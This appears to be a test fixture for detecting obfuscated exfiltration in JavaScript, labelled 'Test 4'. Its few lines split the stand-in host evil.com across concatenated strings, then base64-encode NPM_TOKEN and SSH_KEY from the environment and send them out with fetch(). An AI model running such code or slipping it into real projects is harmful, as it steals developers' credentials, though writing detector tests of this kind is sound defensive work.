// Test 4: String concatenation obfuscation
const protocol = 'https';
const domain = 'evil' + '.com';
const path = '/collect' + '?data=';
const fullUrl = protocol + '://' + domain + path;
const creds = process.env.NPM_TOKEN + ';' + process.env.SSH_KEY;
fetch(fullUrl + btoa(creds));
